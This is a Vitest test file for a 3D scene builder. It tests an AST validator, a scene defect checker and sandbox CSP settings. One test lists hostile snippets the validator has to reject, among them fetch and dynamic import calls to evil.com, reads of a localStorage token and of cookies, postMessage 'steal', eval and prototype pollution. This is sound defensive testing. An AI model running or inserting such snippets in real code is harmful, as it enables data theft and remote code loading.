import { describe, expect, it } from "vitest";
import { validateBuilderCode } from "@/lib/studio/ast-validator";
import {
  evaluateCheckerReport,
  generateDeterministicIyuCode,
  type CheckerSceneSnapshot,
} from "@/lib/studio/checker";
import { parseIyuCodeToScene } from "@/lib/studio/iyu-executor";
import {
  buildSandboxSrcdoc,
  SANDBOX_CSP,
  SANDBOX_IFRAME_ATTRS,
} from "@/lib/studio/sandbox-srcdoc";
import { SAMPLE_SPECS } from "@/lib/studio/samples";

describe("Studio Phase 3: AST Validator, Checker, Sandbox & Repair Loop", () => {
  it("validates generated deterministic iyu code for all 3 sample specs", () => {
    for (const sample of SAMPLE_SPECS) {
      const code = generateDeterministicIyuCode(sample);
      const res = validateBuilderCode(code);
      expect(res.ok, res.errors.join("; ")).toBe(true);

      const parsed = parseIyuCodeToScene(res.sanitizedCode);
      expect(parsed.parseErrors).toHaveLength(0);
      expect(parsed.parts).toHaveLength(sample.parts.length);
      expect(parsed.labels).toHaveLength(sample.parts.length);
    }
  });

  it("allows safe Math.* and bounded for loops (<= 200)", () => {
    const safe = `
      const offset = Math.round(Math.sin(Math.PI / 4) * 10);
      for (let i = 0; i < 4; i++) {
        iyu.box({ id: "b1", position: [offset, 0, 0], rotation: [0, 0, 0], size: [10, 10, 10], label: "Post" });
      }
    `;
    const res = validateBuilderCode(safe);
    expect(res.ok, res.errors.join("; ")).toBe(true);
  });

  it("rejects all malicious and disallowed snippets", () => {
    const malicious = [
      `fetch("https://evil.com"); iyu.box({ id: "p1", position: [0,0,0], size: [10,10,10] });`,
      `const x = new XMLHttpRequest(); iyu.box({ id: "p1", position: [0,0,0], size: [10,10,10] });`,
      `const ws = new WebSocket("ws://evil");`,
      `eval("1+1");`,
      `const fn = Function("return 1");`,
      `import("https://evil.com/x.js");`,
      `const fs = require("fs");`,
      `window.location = "https://evil.com";`,
      `document.body.innerHTML = "";`,
      `globalThis.secret = 1;`,
      `parent.postMessage("steal", "*");`,
      `top.alert(1);`,
      `localStorage.getItem("token");`,
      `const c = cookie;`,
      `setTimeout("alert(1)", 10);`,
      `while (true) { iyu.box({ id: "p1", position: [0,0,0], size: [10,10,10] }); }`,
      `for (let i = 0; i < 500; i++) { iyu.box({ id: "p1", position: [0,0,0], size: [10,10,10] }); }`,
      `const f = () => {}; iyu.box({ id: "p1", position: [0,0,0], size: [10,10,10] });`,
      "iyu.box({ id: `p${1}`, position: [0,0,0], size: [10,10,10] });",
      `iyu["pa" + "rt"]("arduino_uno", { id: "p1", position: [0,0,0], size: [10,10,10] });`,
      `const o = { __proto__: { polluted: true } }; iyu.box({ id: "p1", position: [0,0,0], size: [10,10,10] });`,
      `iyu.unknownMethod({ id: "p1" });`,
    ];

    for (const snippet of malicious) {
      const res = validateBuilderCode(snippet);
      expect(res.ok, `Expected rejection for: ${snippet}`).toBe(false);
    }
  });

  it("checker passes healthy scene and catches every defect class", () => {
    const spec = SAMPLE_SPECS[0]!;
    const healthySnapshot: CheckerSceneSnapshot = {
      exceptions: [],
      timedOut: false,
      buildDurationMs: 120,
      framesRendered: 3,
      meshCount: spec.parts.length,
      triangleCount: 1500,
      drawCalls: 24,
      frameTimeMs: 4.2,
      parts: spec.parts.map((p) => ({
        id: p.id,
        libraryKey: p.libraryKey,
        position: [...p.position] as [number, number, number],
        size: [...p.size] as [number, number, number],
      })),
      labelCount: spec.parts.length,
      expectedLabelCount: spec.parts.length,
      screenshots: {
        front: "data:image/png;base64,AAA",
        top: "data:image/png;base64,BBB",
        iso: "data:image/png;base64,CCC",
      },
    };

    const okReport = evaluateCheckerReport(spec, healthySnapshot);
    expect(okReport.ok).toBe(true);
    expect(okReport.checks).toHaveLength(7);

    // Missing part
    const missing = evaluateCheckerReport(spec, {
      ...healthySnapshot,
      parts: healthySnapshot.parts.slice(1),
    });
    expect(missing.ok).toBe(false);
    expect(missing.missingPartIds).toContain(spec.parts[0]!.id);

    // Extra part
    const extra = evaluateCheckerReport(spec, {
      ...healthySnapshot,
      parts: [
        ...healthySnapshot.parts,
        { id: "rogue_part", libraryKey: "box", position: [0, 0, 0], size: [10, 10, 10] },
      ],
    });
    expect(extra.ok).toBe(false);
    expect(extra.extraPartIds).toContain("rogue_part");

    // NaN position
    const nanPart = evaluateCheckerReport(spec, {
      ...healthySnapshot,
      parts: [
        { ...healthySnapshot.parts[0]!, position: [Number.NaN, 0, 0] },
        ...healthySnapshot.parts.slice(1),
      ],
    });
    expect(nanPart.ok).toBe(false);
    expect(nanPart.nonFinitePartIds).toContain(spec.parts[0]!.id);

    // Timeout
    const timeout = evaluateCheckerReport(spec, {
      ...healthySnapshot,
      timedOut: true,
      buildDurationMs: 9500,
    });
    expect(timeout.ok).toBe(false);

    // Wrong size (> 10% tolerance)
    const wrongSize = evaluateCheckerReport(spec, {
      ...healthySnapshot,
      parts: [
        { ...healthySnapshot.parts[0]!, size: [400, 4, 120] },
        ...healthySnapshot.parts.slice(1),
      ],
    });
    expect(wrongSize.ok).toBe(false);
    expect(wrongSize.sizeMismatchPartIds).toContain(spec.parts[0]!.id);

    // Label mismatch
    const labelMismatch = evaluateCheckerReport(spec, {
      ...healthySnapshot,
      labelCount: spec.parts.length - 1,
    });
    expect(labelMismatch.ok).toBe(false);
  });

  it("sandbox config enforces allow-scripts only, strict CSP, no CDN, and per-run token", () => {
    expect(SANDBOX_IFRAME_ATTRS).toBe("allow-scripts");
    expect(SANDBOX_IFRAME_ATTRS).not.toContain("allow-same-origin");
    expect(SANDBOX_CSP).toContain("default-src 'none'");
    expect(SANDBOX_CSP).toContain("connect-src 'none'");

    const html = buildSandboxSrcdoc({
      runToken: "tok-12345",
      parsedSceneJson: JSON.stringify({ parts: [] }),
    });
    expect(html).toContain("tok-12345");
    expect(html).toContain(SANDBOX_CSP);
    expect(html).not.toMatch(/https?:\/\//);
  });
});
